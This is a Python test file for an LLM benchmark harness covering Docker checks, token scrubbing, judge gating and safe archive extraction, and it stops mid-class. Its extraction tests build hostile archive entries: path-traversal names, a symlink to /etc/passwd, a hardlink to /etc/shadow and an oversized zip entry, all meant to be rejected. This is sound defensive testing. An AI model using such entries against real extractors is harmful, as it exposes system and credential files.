"""Offline regression & contract tests for Docker preflight, AA Docker workspace suites, and Open-RE suites."""
from __future__ import annotations

import copy
import io
import json
import os
import subprocess
import sys
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
BENCH = ROOT / "benchmarks"
for p in (str(ROOT), str(BENCH)):
    if p not in sys.path:
        sys.path.insert(0, p)

import httpx

import mac_cad
import mac_enterprise
import mac_terminal
from benchmarks import cli_provider_bridge as cpb
from benchmarks.frontier_scorecard import aggregate_artifacts
from benchmarks.suites import GAMBIT_CATALOG, docker_sandbox as ds, open_re
from benchmarks.suites.runtime import OpenAICompatClient
from dashboard import config as dcfg, orchestrator as dorch, state as dstate


_CANONICAL_TB_IDS = (
    "terminal-bench/cargo-flight-dispatch",
    "terminal-bench/music-harmony",
    "terminal-bench/production-planning",
)


def _make_mac_rows(n: int, passed: int | None = None) -> list[dict]:
    p_cnt = n if passed is None else passed
    ids = _CANONICAL_TB_IDS if n == 3 else tuple(f"t{i}" for i in range(n))
    return [{"id": ids[i], "status": "pass" if i < p_cnt else "wrong"} for i in range(n)]


def _real_code2video_html() -> str:
    return (
        "<!DOCTYPE html><html><head><meta charset='utf-8'><title>Explainer</title></head>"
        "<body><canvas id='stage' width='1280' height='720'></canvas>"
        "<div id='hud'><button id='play'>Play</button><input id='scrub' type='range' min='0' max='100' value='0'></div>"
        "<script>"
        "const canvas = document.getElementById('stage'); const ctx = canvas.getContext('2d');"
        "const scrub = document.getElementById('scrub'); let t = 0; let playing = true;"
        "document.getElementById('play').addEventListener('click', () => { playing = !playing; });"
        "scrub.addEventListener('input', (e) => { t = Number(e.target.value) / 100; });"
        "function drawScene(p) { ctx.clearRect(0, 0, 1280, 720); ctx.fillStyle = '#0f172a'; ctx.fillRect(0, 0, 1280, 720);"
        "ctx.fillStyle = '#38bdf8'; ctx.fillRect(100 + p * 900, 300, 80, 80); ctx.fillStyle = '#fff'; ctx.fillText('S' + Math.floor(p * 3), 40, 60); }"
        "function frame() { if (playing) { t = (t + 0.005) % 1; scrub.value = Math.round(t * 100); } drawScene(t); requestAnimationFrame(frame); }"
        "requestAnimationFrame(frame);</script></body></html>"
    )


class TestBugFixesAndDockerHelpers(unittest.TestCase):
    def test_hf_token_managed_and_scrubbed_for_all_unauthorized_stages(self) -> None:
        self.assertIn("HF_TOKEN", dcfg.MANAGED_ENV_VARS)
        self.assertIn("HF_TOKEN", cpb._ALL_CLOUD_KEYS)
        self.assertIn("HUGGING_FACE_HUB_TOKEN", cpb._ALL_CLOUD_KEYS)
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            env_path = tmp / ".env"
            with mock.patch.dict(os.environ, {"HUGGING_FACE_HUB_TOKEN": "hf_legacy_dummy_val"}, clear=False):
                os.environ.pop("HF_TOKEN", None)
                dcfg.set_env_var(env_path, "HF_TOKEN", "hf_test_dummy_token_value")
                st = dcfg.get_env_status(env_path)
                self.assertTrue(st["HF_TOKEN"]["is_set"])
                self.assertNotIn("hf_test_dummy_token_value", json.dumps(st))

                reg = dcfg.RigRegistry(tmp / "rigs.json")
                store = dstate.DashboardStore(tmp / "state.db")
                orch = dorch.Orchestrator(reg, store, runs_root=tmp / "runs")
                try:
                    # Both tokens scrubbed for unrelated non-CLI and CLI stages
                    env_local = orch._build_child_env({"provider": "local", "auth_mode": "none", "options": {}}, {})
                    self.assertNotIn("HF_TOKEN", env_local)
                    self.assertNotIn("HUGGING_FACE_HUB_TOKEN", env_local)
                    env_cli = orch._build_child_env({"provider": "cli-claude", "auth_mode": "cli_headless", "options": {}}, {})
                    self.assertNotIn("HF_TOKEN", env_cli)
                    self.assertNotIn("HUGGING_FACE_HUB_TOKEN", env_cli)
                    # Preserved ONLY when explicitly authorized via keep_env_names
                    env_auth = orch._build_child_env(
                        {"provider": "cli-claude", "auth_mode": "cli_headless", "options": {}},
                        {},
                        keep_env_names=("HF_TOKEN", "HUGGING_FACE_HUB_TOKEN"),
                    )
                    self.assertEqual(env_auth.get("HF_TOKEN"), "hf_test_dummy_token_value")
                    self.assertEqual(env_auth.get("HUGGING_FACE_HUB_TOKEN"), "hf_legacy_dummy_val")
                finally:
                    orch.shutdown()
                    store.close()

    def test_parse_docker_port_handles_windows_loopback_and_rejects_nonloopback(self) -> None:
        self.assertEqual(mac_enterprise._parse_docker_port("[::]:32768\n0.0.0.0:32768\n"), "127.0.0.1:32768")
        self.assertEqual(mac_enterprise._parse_docker_port("127.0.0.1:40123\n"), "127.0.0.1:40123")
        self.assertEqual(mac_enterprise._parse_docker_port("[::1]:40555\n"), "[::1]:40555")
        self.assertEqual(mac_enterprise._parse_docker_port("[::]:51000\n"), "[::1]:51000")
        self.assertEqual(mac_enterprise._parse_docker_port(":::52000\n"), "[::1]:52000")
        for bad in ("   \n", "192.0.2.10:8080\n", "127.0.0.1:99999\n", "127.0.0.1:abc\n"):
            with self.assertRaises(RuntimeError):
                mac_enterprise._parse_docker_port(bad)

    def test_check_docker_daemon_os_mode_and_fail_fast_guards(self) -> None:
        with mock.patch("shutil.which", return_value=None):
            ok, msg = mac_enterprise.check_docker_daemon()
            self.assertFalse(ok)
            self.assertIn("Docker", msg)
        with mock.patch("shutil.which", return_value="docker"), mock.patch(
            "subprocess.run", return_value=SimpleNamespace(returncode=0, stdout="29.5.3|windows\n", stderr="")
        ):
            ok, msg = mac_enterprise.check_docker_daemon()
            self.assertFalse(ok)
            self.assertIn("Linux containers", msg)
        with mock.patch("shutil.which", return_value="docker"), mock.patch(
            "subprocess.run", return_value=SimpleNamespace(returncode=0, stdout="29.5.3|linux\n", stderr="")
        ):
            ok, ver = mac_enterprise.check_docker_daemon()
            self.assertTrue(ok)
            self.assertEqual(ver, "29.5.3")
        with mock.patch.object(mac_terminal, "check_docker_daemon", return_value=(False, "Docker down")):
            with self.assertRaisesRegex(RuntimeError, "Docker down"):
                mac_terminal.run([], SimpleNamespace(), {}, "model")
        with mock.patch.object(mac_cad, "check_docker_daemon", return_value=(False, "Docker down")):
            with self.assertRaisesRegex(RuntimeError, "Docker down"):
                mac_cad.build()

    def test_mac_enterprise_agent_retry_usage_and_msg_normalization(self) -> None:
        calls: list[dict] = []

        def fake_post(_url, **kwargs):
            calls.append(copy.deepcopy(kwargs["json"]))
            if len(calls) == 1:
                return httpx.Response(429, headers={"Retry-After": "0"}, request=httpx.Request("POST", "http://x/chat/completions"))
            if len(calls) == 2:
                body = {
                    "model": "gpt-6.3-astra",
                    "choices": [{
                        "index": 0, "finish_reason": "tool_calls",
                        "message": {
                            "role": "assistant",
                            "content": [{"type": "text", "text": "Calling tool"}],
                            "reasoning_content": "secret-trace",
                            "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "ping", "arguments": '{"n": 1}'}}],
                        },
                    }],
                    "usage": {"prompt_tokens": 20, "completion_tokens": 15},
                }
                return httpx.Response(200, json=body, request=httpx.Request("POST", "http://x/chat/completions"))
            body = {
                "model": "gpt-6.3-astra",
                "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": "Done"}}],
                "usage": {"prompt_tokens": 30, "completion_tokens": 5},
            }
            return httpx.Response(200, json=body, request=httpx.Request("POST", "http://x/chat/completions"))

        args = SimpleNamespace(model="gpt-6.3-astra", url="http://x", timeout=30, no_template_kwargs=True)
        tools = [{"type": "function", "function": {"name": "ping", "parameters": {"type": "object", "properties": {"n": {"type": "integer"}}, "required": ["n"]}}}]
        with mock.patch("time.sleep", return_value=None):
            row = mac_enterprise.agent(
                {"id": "t1", "system": "sys", "prompt": "go"},
                SimpleNamespace(post=fake_post),
                args,
                {"max_completion_tokens": 100},
                tools,
                lambda k, a, _rem: {"pong": a["n"]},
            )
        self.assertEqual(row["status"], "finished")
        self.assertEqual(row["input"], 50)
        self.assertEqual(row["output"], 20)
        replayed = calls[2]["messages"][2]
        self.assertEqual(replayed["content"], "Calling tool")
        self.assertNotIn("reasoning_content", replayed)

    def test_scorecard_composite_invariance_with_re_and_trait_suites(self) -> None:
        base_term = {
            "schema": "openllms-mac/5", "model": "m", "pack": "p", "panel": "terminal",
            "summary": {"state": "scored", "attempts": 3, "pass_pct": 100.0, "outcomes": {"pass": 3}},
            "rows": _make_mac_rows(3),
        }
        gdp_doc = {
            "schema": "openllms-gambit/1.0", "suite": "gdpval_docker", "name": "GDPval",
            "family": "Agentic & Enterprise", "provenance": "docker_sandbox_public", "diagnostic_trait": False,
            "summary": {"state": "scored", "n": 12, "score_pct": 80.0, "errors": 0, "leaks": 0},
        }
        sc_before = aggregate_artifacts(model="m", pack="p", terminal_doc=base_term, gambit_docs={"gdpval_docker": gdp_doc})
        fake_an = mock.MagicMock()
        fake_an.effective_max_tokens.return_value = 512
        fake_an.run_tool_loop.side_effect = lambda _s, _u, _t, disp, **_kw: (
            disp("run_python", {"code": "print(1)"}),
            {"final_text": json.dumps({"answer": 0}), "turns": 2, "completion_tokens": 10, "leaks": 0, "turn_limit": False},
        )[1]
        re_doc = open_re.run_analyst_agent_re(fake_an, fast=True)
        fake_j = SimpleNamespace(model="other-judge")
        fake_p = mock.MagicMock()
        fake_p.model = "cand-model"
        fake_p.effective_max_tokens.return_value = 512
        fake_p.chat.return_value = {"content": "ok", "finish_reason": "stop", "completion_tokens": 10, "leaks": 0}
        with mock.patch.object(open_re, "judge_rubric_criteria", return_value=[True, False, True, False]):
            pb_doc = open_re.run_personality_bench_re(fake_p, fast=True, judge_client=fake_j)

        sc_after = aggregate_artifacts(
            model="m", pack="p", terminal_doc=base_term,
            gambit_docs={"gdpval_docker": gdp_doc, "analyst_agent_re": re_doc, "personality_bench_re": pb_doc},
        )
        # Upstream composite and Headroom v3 MUST remain completely invariant when Open-RE/trait suites are added.
        self.assertEqual(sc_before["summary"]["gambit_upstream_composite"], 90.0)
        self.assertEqual(sc_after["summary"]["gambit_upstream_composite"], 90.0)
        self.assertEqual(sc_after["summary"]["gambit_upstream_count"], 2)
        self.assertEqual(sc_after["summary"]["gambit_reconstructed_count"], 1)
        self.assertEqual(sc_after["summary"]["headroom_v3_composite"], sc_before["summary"]["headroom_v3_composite"])
        self.assertEqual(sc_after["pillars"]["personality_bench_re"]["score_pct"], 50.0)
        self.assertTrue(sc_after["pillars"]["personality_bench_re"]["diagnostic_trait"])

    def test_orchestrator_rejects_tools_on_cli_and_docker_when_down(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            reg = dcfg.RigRegistry(tmp / "rigs.json")
            store = dstate.DashboardStore(tmp / "state.db")
            orch = dorch.Orchestrator(reg, store, runs_root=tmp / "runs")
            try:
                with self.assertRaisesRegex(ValueError, "Tool-calling"):
                    orch._validate_run_spec({"rig_id": "cli-claude", "model": "opus", "stages": ["analyst_agent_re"]})
                with mock.patch("benchmarks.mac_enterprise.check_docker_daemon", return_value=(False, "Docker stopped")):
                    with self.assertRaisesRegex(ValueError, "Docker"):
                        orch._validate_run_spec({"rig_id": "anthropic-api", "model": "claude-sonnet-5-6", "stages": ["mac_terminal"]})
                cmd, art = dorch.build_stage_command(
                    "mac_enterprise",
                    {"model": "m", "pack": "p", "wave": "w1", "provider": "anthropic", "auth_mode": "api_key", "options": {"concurrency": 8}},
                    {"id": "anthropic-api"}, tmp / "run", tmp / "pf.jsonl",
                )
                self.assertIn("enterprise", cmd)
                self.assertEqual(cmd[cmd.index("--concurrency") + 1], "1")
                self.assertTrue(art.endswith("enterprise.json"))
                self.assertIn("code2video_re", dorch.PRESETS["visual_coding"]["stages"])
            finally:
                orch.shutdown()
                store.close()


class TestDockerWorkspaceAndOpenRE(unittest.TestCase):
    def test_safe_zip_members_and_windows_paths(self) -> None:
        for bad_path in ("../escape.txt", "/abs/path", "C:\\Windows\\system32\\cmd.exe", "C:/win", "\\\\server\\share\\x", "dir\\..\\evil", "file.txt:stream"):
            self.assertIsNone(ds._safe_rel_posix(bad_path), bad_path)

        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("safe/doc.txt", "hello")
            sym = zipfile.ZipInfo("evil_link")
            sym.external_attr = (0o120777 << 16)
            zf.writestr(sym, "/etc/passwd")
        with zipfile.ZipFile(io.BytesIO(buf.getvalue())) as zf:
            self.assertEqual([m.filename for m in ds._safe_zip_members(zf)], ["safe/doc.txt"])
            with self.assertRaisesRegex(ValueError, "Symlink"):
                ds._safe_zip_members(zf, reject_symlinks=True)
        with self.assertRaisesRegex(ValueError, "Symlink"):
            ds._validate_zip_bytes(buf.getvalue(), max_total_bytes=4096)

    def test_tar_extractor_and_rubrics(self) -> None:
        pos, neg = ds.self_check_docker_extractors()
        self.assertTrue(pos and neg)
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:") as tar:
            data = b"a,b\n1,2\n"
            ti = tarfile.TarInfo("output/sub/ok.csv")
            ti.size = len(data)
            tar.addfile(ti, io.BytesIO(data))
            hl = tarfile.TarInfo("output/hl")
            hl.type = tarfile.LNKTYPE
            hl.linkname = "/etc/shadow"
            tar.addfile(hl)
        out = ds._extract_tar_regular_files(buf.getvalue(), root_name="output")
        self.assertEqual([name for name, _ in out], ["sub/ok.csv"])

    def test_open_re_runners_stratification_artifacts_and_guardrails(self) -> None:
        # 1. analyst_agent_re: task-specific oracle mock with run_python call passes 100%, zero tool call fails!
        an_items = open_re.ANALYST_TASKS[:GAMBIT_CATALOG["analyst_agent_re"]["fast_n"]]
        an_idx = {"i": 0}
        fake_an = mock.MagicMock()
        fake_an.effective_max_tokens.return_value = 1024

        def oracle_an(_s, usr, _t, disp, **_kw):
            task = an_items[an_idx["i"]]
            an_idx["i"] += 1
            first_file = sorted(task["files"].keys())[0]
            tool_out = json.loads(disp("run_python", {"code": f"import pathlib; _ = pathlib.Path({first_file!r}).read_text(); print({task['expected']!r})"}))
            self.assertTrue(tool_out["ok"], tool_out)
            self.assertTrue(tool_out["stdout"].strip())
            return {"final_text": json.dumps({"answer": task["expected"]}), "turns": 2, "completion_tokens": 100, "leaks": 0, "turn_limit": False}

        fake_an.run_tool_loop.side_effect = oracle_an
        res_an = open_re.run_analyst_agent_re(fake_an, fast=True)
        self.assertEqual(res_an["summary"]["n"], GAMBIT_CATALOG["analyst_agent_re"]["fast_n"])
        self.assertEqual(res_an["summary"]["score_pct"], 100.0)
        self.assertEqual(len({r["id"].split("_", 2)[1] for r in res_an["rows"]}), 6)  # stratified across all 6 blocks

        no_py_idx = {"i": 0}
        fake_no_py = mock.MagicMock()
        fake_no_py.effective_max_tokens.return_value = 1024

        def no_py_reply(_s, _usr, _t, _d, **_kw):
            task = an_items[no_py_idx["i"]]
            no_py_idx["i"] += 1
            return {"final_text": json.dumps({"answer": task["expected"]}), "turns": 1, "completion_tokens": 50, "leaks": 0, "turn_limit": False}

        fake_no_py.run_tool_loop.side_effect = no_py_reply
        res_no_py = open_re.run_analyst_agent_re(fake_no_py, fast=True)
        self.assertEqual(res_no_py["summary"]["score_pct"], 0.0)

        # 2. automation_bench_re: complete oracle workflow THEN violate rolling cap (manager_approved=False!) -> objective_passed=True, status=guardrail_violation!
        sc_ref = next(s for s in open_re.AUTOMATION_SCENARIOS if s["id"] == "auto_policy_split_01")
        fake_au = mock.MagicMock()
        fake_au.effective_max_tokens.return_value = 1024

        def oracle_plus_violation(_s, usr, _t, disp, **_kw):
            if "TK-S101" in usr or "AC-S01" in usr:
                for cname, cargs in sc_ref["oracle_calls"]:
                    disp(cname, cargs)
                # Exceeds 30-day rolling $500 structuring cap ($255 prior + $350 = $605) with manager_approved=False
                disp("issue_refund", {"invoice_id": "INV-S201", "amount": 350, "manager_approved": False})
            return {"final_text": "done", "turns": 3, "completion_tokens": 80, "leaks": 0, "turn_limit": False}

        fake_au.run_tool_loop.side_effect = oracle_plus_violation
        res_au = open_re.run_automation_bench_re(fake_au, fast=True)
        row_ref = next(r for r in res_au["rows"] if r["id"] == "auto_policy_split_01")
        self.assertTrue(row_ref["objective_passed"])
        self.assertEqual(row_ref["status"], "guardrail_violation")
        self.assertTrue(any("30d total" in v for v in row_ref["guardrail_violations"]))
        self.assertGreaterEqual(res_au["extra"]["guardrail_violations"], 1)
        # Stratified across all 5 families in fast mode
        self.assertEqual(len({r["id"].rsplit("_", 1)[0] for r in res_au["rows"]}), 5)

        # 3. All 4 deterministic Open-RE self-checks pass
        for name, fn in (
            ("analyst_agent_re", open_re._sc_analyst),
            ("automation_bench_re", open_re._sc_automation),
            ("calendar_bench_re", open_re._sc_calendar),
            ("code2video_re", open_re._sc_code2video),
        ):
            pos, neg = fn()
            self.assertTrue(pos and neg, f"{name} self-check failed")

        # 4. personality_bench_re: requires judge, forbids self-judge, stratifies all 4 traits, enforces strict bool verdicts
        with self.assertRaisesRegex(RuntimeError, "judge"):
            open_re.run_personality_bench_re(mock.MagicMock(), fast=True, judge_client=None)
        same_m = SimpleNamespace(model="gpt-x")
        with self.assertRaisesRegex(ValueError, "self-judging"):
            open_re.run_personality_bench_re(same_m, fast=True, judge_client=SimpleNamespace(model="gpt-x"))
        fake_p = mock.MagicMock()
        fake_p.model = "cand"
        fake_p.effective_max_tokens.return_value = 256
        fake_p.chat.return_value = {"content": "answer", "finish_reason": "stop", "completion_tokens": 20, "leaks": 0}
        with mock.patch.object(open_re, "judge_rubric_criteria", return_value=[True, False, True, False]):
            res_p = open_re.run_personality_bench_re(fake_p, fast=True, judge_client=SimpleNamespace(model="judge"))
        self.assertEqual(len({r["trait"] for r in res_p["rows"]}), 4)
        self.assertEqual(res_p["summary"]["score_pct"], 50.0)
        # Non-bool / wrong-length judge verdicts become error rows while preserving candidate token/leak counts
        fake_p.chat.return_value = {"content": "answer", "finish_reason": "stop", "completion_tokens": 33, "leaks": 2}
        for bad_verdict in ([1, 0, 1, 0], ["yes", "no", "yes", "no"], [True, None, True, False], [True, False]):
            with mock.patch.object(open_re, "judge_rubric_criteria", return_value=bad_verdict):
                res_bv = open_re.run_personality_bench_re(fake_p, fast=True, judge_client=SimpleNamespace(model="judge"))
            self.assertEqual(res_bv["summary"]["state"], "invalid")
            self.assertEqual(res_bv["rows"][0]["completion_tokens"], 33)
            self.assertEqual(res_bv["rows"][0]["leaks"], 2)
        # Blank model names rejected; content_filter & truncated_empty keep rubric_score=0.0
        with self.assertRaisesRegex(ValueError, "non-empty"):
            open_re.run_personality_bench_re(SimpleNamespace(model=""), fast=True, judge_client=SimpleNamespace(model="judge"))
        fake_p.chat.return_value = {"content": "", "finish_reason": "content_filter", "completion_tokens": 5, "leaks": 0}
        res_cf = open_re.run_personality_bench_re(fake_p, fast=True, judge_client=SimpleNamespace(model="judge"))
        self.assertEqual(res_cf["rows"][0]["status"], "refused")
        self.assertEqual(res_cf["rows"][0]["rubric_score"], 0.0)
        fake_p.chat.return_value = {"content": "   ", "finish_reason": "length", "completion_tokens": 1024, "leaks": 0}
        res_cut = open_re.run_personality_bench_re(fake_p, fast=True, judge_client=SimpleNamespace(model="judge"))
        self.assertEqual(res_cut["rows"][0]["status"], "cut")
        self.assertEqual(res_cut["rows"][0]["rubric_score"], 0.0)


class TestRound1AndRound2Regressions(unittest.TestCase):
    def test_atlas_zip_isolation_and_oversized_fail_fast(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            zp = Path(td) / "env12.zip"
            with zipfile.ZipFile(zp, "w") as zf:
                zf.writestr("task-a/environment/workspace/data.csv", "a,b\n1,2\n")
                zf.writestr("env12/task-a/environment/start-files/memo.txt", "memo")
                zf.writestr("task-a/tests/rubric.json", '{"secret": true}')
                zf.writestr("task-a/tests/judge_guidance.md", "leak")
                zf.writestr("task-a/tests/test.sh", "echo leak")
                zf.writestr("task-a/environment/workspace/rubric.json", '{"secret": true}')
                zf.writestr("task-b/environment/workspace/other.csv", "9,9\n")
            staged = ds._extract_atlas_task_files(zp, "task-a")
            self.assertEqual(sorted(p for p, _ in staged), ["start-files/memo.txt", "workspace/data.csv"])
            with self.assertRaisesRegex(ValueError, "exceeds staging limit"):
                ds._extract_atlas_task_files(zp, "task-a", max_single_bytes=3)
            with self.assertRaisesRegex(RuntimeError, "zero environment files"):
                ds._extract_atlas_task_files(zp, "missing-task")

    def test_judge_gating_omniscience_hf_scrub_and_self_judge(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            tmp = Path(td)
            reg = dcfg.RigRegistry(tmp / "rigs.json")
            store = dstate.DashboardStore(tmp / "state.db")
            orch = dorch.Orchestrator(reg, store, runs_root=tmp / "runs")
            try:
                opts = {"judge_model": "claude-haiku-5-5", "judge_provider": "anthropic", "judge_api_key_env": "ANTHROPIC_API_KEY"}
                with mock.patch.dict(os.environ, {}, clear=False):
                    os.environ.pop("ANTHROPIC_API_KEY", None)
                    os.environ.pop("HF_TOKEN", None)
                    os.environ.pop("HUGGING_FACE_HUB_TOKEN", None)
                    cmd_math, _ = dorch.build_stage_command(
                        "math_500",
                        {"model": "m", "pack": "p", "wave": "w1", "provider": "local", "auth_mode": "none", "options": opts},
                        {"id": "spark-1", "base_url": "http://127.0.0.1:8000/v1"}, tmp / "run", tmp / "pf.jsonl",
                    )
                    self.assertNotIn("--judge-model", cmd_math)
                    self.assertFalse(dorch._should_attach_gambit_judge("aa_lcr", opts))
                    self.assertFalse(dorch._should_attach_gambit_judge("omniscience_all", opts))
                    with self.assertRaisesRegex(ValueError, "HF_TOKEN"):
                        orch._validate_run_spec({"rig_id": "cli-claude", "model": "opus", "stages": ["hle_diamond"]})
                    with self.assertRaisesRegex(ValueError, "ANTHROPIC_API_KEY"):
                        orch._validate_run_spec({"rig_id": "cli-claude", "model": "opus", "stages": ["healthbench"], "options": opts})
                with mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": "sk-ant-dummy", "OPENAI_API_KEY": "sk-oai-dummy"}, clear=False):
                    self.assertTrue(dorch._should_attach_gambit_judge("omniscience_all", opts))
                    with self.assertRaisesRegex(ValueError, "self-judging"):
                        orch._validate_run_spec({
                            "rig_id": "anthropic-api", "model": "claude-haiku-4-5", "stages": ["healthbench"],
                            "options": opts | {"judge_model": "claude-haiku-4-5"},
                        })
                    with self.assertRaisesRegex(ValueError, "self-judging"):
                        orch._validate_run_spec({
                            "rig_id": "openai-api", "model": "gpt-6.3-astra", "stages": ["healthbench"],
                            "options": {"judge_model": "gpt-6.3-astra", "judge_provider": "openai"},
                        })
                    # Custom judge URL on real rig with empty provider rejects self-judge
                    with self.assertRaisesRegex(ValueError, "self-judging"):
                        orch._validate_run_spec({
                            "rig_id": "openai-api", "model": "gpt-6.3-astra", "stages": ["healthbench"],
                            "options": {"judge_model": "gpt-6.3-astra", "judge_url": "http://127.0.0.1:9999/v1", "judge_provider": ""},
                        })
                    with self.assertRaisesRegex(ValueError, "self-judging"):
                        orch._validate_run_spec({
                            "rig_id": "anthropic-api", "model": "claude-opus-5-5", "stages": ["healthbench"],
                            "options": opts | {"judge_model": "claude-opus-5-5"},
                        })
                    # Default Anthropic Haiku 5.5 swaps safely to 4.5
                    _, _, v_opts, *_ = orch._validate_run_spec({
                        "rig_id": "anthropic-api", "model": "claude-haiku-5-5", "stages": ["healthbench"],
                        "options": opts,
                    })
                    self.assertEqual(v_opts["judge_model"], "claude-haiku-4-5-20251001")
                    # Blank judge_api_key_env on cloud provider resolves DEFAULT_API_KEY_ENVS & rejects openai-compat w/o URL
                    self.assertFalse(dorch._judge_configured({"judge_model": "m", "judge_provider": "openai-compat", "judge_url": ""}))
                    self.assertTrue(dorch._should_attach_gambit_judge("aa_lcr", {"judge_model": "claude-haiku-5-5", "judge_provider": "anthropic"}))
                    env_cloud = orch._build_child_env({"provider": "anthropic", "auth_mode": "api_key", "options": {}}, {})
                    self.assertEqual(env_cloud.get("ANTHROPIC_API_KEY"), "sk-ant-dummy")
                with mock.patch.dict(os.environ, {}, clear=False):
                    os.environ.pop("ANTHROPIC_API_KEY", None)
                    self.assertFalse(dorch._should_attach_gambit_judge("aa_lcr", {"judge_model": "claude-haiku-5-5", "judge_provider": "anthropic"}))
                    self.assertIn("HUGGING_FACE_HUB_TOKEN", dcfg.MANAGED_ENV_VARS)
            finally:
                orch.shutdown()
                store.close()

    def test_atlas_penalties_zero_denom_and_string_criteria(self) -> None:
        secs = [
            {"name": "S1", "gates": [{"criterion": "g1"}], "criteria": [{"weight": 4.0}, {"weight": 0.0}]},
            {"name": "S2", "gates": [], "criteria": [{"weight": 6.0}]},
            {"name": "P", "gates": [], "criteria": [{"weight": -2.5}]},
        ]
        sc, fg = ds.score_atlas_sections(secs, [False, True, True, True, True])
        self.assertEqual(sc, 0.35)
        self.assertEqual(fg, ["S1"])
        sc2, fg2 = ds.score_atlas_sections(secs, [True, True, False, True, False])
        self.assertEqual(sc2, 1.0)
        self.assertEqual(fg2, [])
        # String criteria normalize cleanly
        sc_str, _ = ds.score_atlas_sections([{"name": "S", "gates": ["g"], "criteria": ["c1"]}], [True, True])
        self.assertEqual(sc_str, 1.0)
        # Zero positive denominator & bool/NaN weights rejected
        for bad_w in (0.0, True, float("nan"), float("inf")):
            with self.assertRaises(ValueError):
                ds.score_atlas_sections([{"name": "S", "gates": [], "criteria": [{"weight": bad_w}]}], [True])

    def test_briefcase_binary_filter_overviews_and_missing_output_zero(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            cache = Path(td)
            tasks_p = cache / "tasks.jsonl"
            checks_p = cache / "checks.jsonl"
            tasks_p.write_text(
                "\n".join(json.dumps({
                    "task_id": f"t{i}", "task_md_path": f"t{i}/task.md",
                    "scenario_overview_path": "shared/scenario.md", "week_overview_path": "w1/week.md",
                    "deliverable_filenames": ["memo.docx"],
                }) for i in (1, 2)) + "\n",
                encoding="utf-8",
            )
            checks_p.write_text(
                json.dumps({"task_id": "t1", "check_id": "c1", "taskdoer_output_file": "memo.docx", "scoring_type": "binary", "check_description": "bin"}) + "\n"
                + json.dumps({"task_id": "t2", "check_id": "c2", "taskdoer_output_file": "memo.docx", "scoring_type": "binary", "check_description": "bin2"}) + "\n"
                + json.dumps({"task_id": "t1", "check_id": "p1", "scoring_type": "pairwise", "check_description": "A vs B"}) + "\n",
                encoding="utf-8",
            )
            seen: list[dict] = []

            def fake_agent(_client, _ws, _sys, prompt, **_kw):
                outs = ["memo.docx"] if "t1/task.md" in prompt else []
                seen.append({"prompt": prompt, "outs": outs})
                return {"final_text": "done", "turns": 1, "completion_tokens": 10, "leaks": 0}, outs, "bundle"

            ws_cm = mock.MagicMock()
            ws_cm.__enter__.return_value = mock.MagicMock()
            with mock.patch.object(ds, "ensure_workspace_image", return_value="img"), \
                 mock.patch.object(ds, "_check_host_doc_parsers", return_value=None), \
                 mock.patch.object(ds, "download_cached", side_effect=lambda u, *a, **k: tasks_p if u.endswith("tasks.jsonl") else checks_p), \
                 mock.patch.object(ds, "_download_hf_asset_bytes", side_effect=lambda u, *a, **k: b"SCEN" if u.endswith("scenario.md") else (b"WEEK" if u.endswith("week.md") else b"TASK")), \
                 mock.patch.object(ds, "DockerWorkspace", return_value=ws_cm), \
                 mock.patch.object(ds, "run_docker_workspace_agent", side_effect=fake_agent), \
                 mock.patch.object(ds, "judge_rubric_criteria", return_value=[True]):
                res = ds.run_aa_briefcase_lite(mock.MagicMock(), fast=True, cache_dir=cache, judge_client=SimpleNamespace(model="j"))
            self.assertEqual(res["extra"]["skipped_pairwise_checks"], 1)
            self.assertIn("SCEN", seen[0]["prompt"])
            self.assertIn("WEEK", seen[0]["prompt"])
            row_by_id = {r["id"]: r for r in res["rows"]}
            self.assertEqual(row_by_id["t1"]["rubric_score"], 1.0)
            self.assertEqual(row_by_id["t2"]["rubric_score"], 0.0)
            self.assertEqual(row_by_id["t2"]["reason"], "missing_output_deliverables")

    def test_real_openpyxl_zip_bomb_and_docker_cleanup(self) -> None:
        # Real openpyxl round-trip (now installed in .venv!)
        import openpyxl
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Model"
        ws["A1"] = 10
        ws["B1"] = "=A1*2"
        xb = io.BytesIO()
        wb.save(xb)
        wb.close()
        txt = ds.extract_readable_text("model.xlsx", xb.getvalue())
        self.assertIn("A1:10", txt)
        self.assertIn("B1:=A1*2", txt)
        self.assertNotIn("C1:", txt)

        # Real decompressed byte cap defeats oversized entries, rejects mismatched CRC, and bounds total archive
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("payload.xml", b"X" * 5000)
        with zipfile.ZipFile(io.BytesIO(buf.getvalue()), "r") as zf:
            with self.assertRaisesRegex(ValueError, "real decompressed byte limit"):
                ds._read_zip_member_bounded(zf, zf.infolist()[0], 512)
        with self.assertRaisesRegex(ValueError, "exceeds extraction limit|exceeds real decompressed byte limit"):
            ds._validate_zip_bytes(buf.getvalue(), max_total_bytes=1024)
        with zipfile.ZipFile(io.BytesIO(buf.getvalue()), "r") as zf:
            spoof = zf.infolist()[0]
            spoof.file_size = 10
            with self.assertRaises(zipfile.BadZipFile):
                ds._read_zip_member_bounded(zf, spoof, 512)

        # Size limits accommodate real upstream Briefcase/GDPval media & reject non-canonical tar names
        self.assertGreaterEqual(ds._MAX_SINGLE_FILE_BYTES, 64 * 1024 * 1024)
        self.assertGreaterEqual(ds._MAX_TAR_BYTES, 128 * 1024 * 1024)
        bad_tar = io.BytesIO()
        with tarfile.open(fileobj=bad_tar, mode="w:") as tar:
            ti = tarfile.TarInfo("output/bad\\name.csv")
            ti.size = 1
            tar.addfile(ti, io.BytesIO(b"x"))
        with self.assertRaisesRegex(ValueError, "backslash"):
            ds._extract_tar_regular_files(bad_tar.getvalue(), root_name="output")

        # _docker_exec_tar reads via docker exec tar inside tmpfs mount namespace
        seen_tar_cmd: list[str] = []

        class _FakeProc:
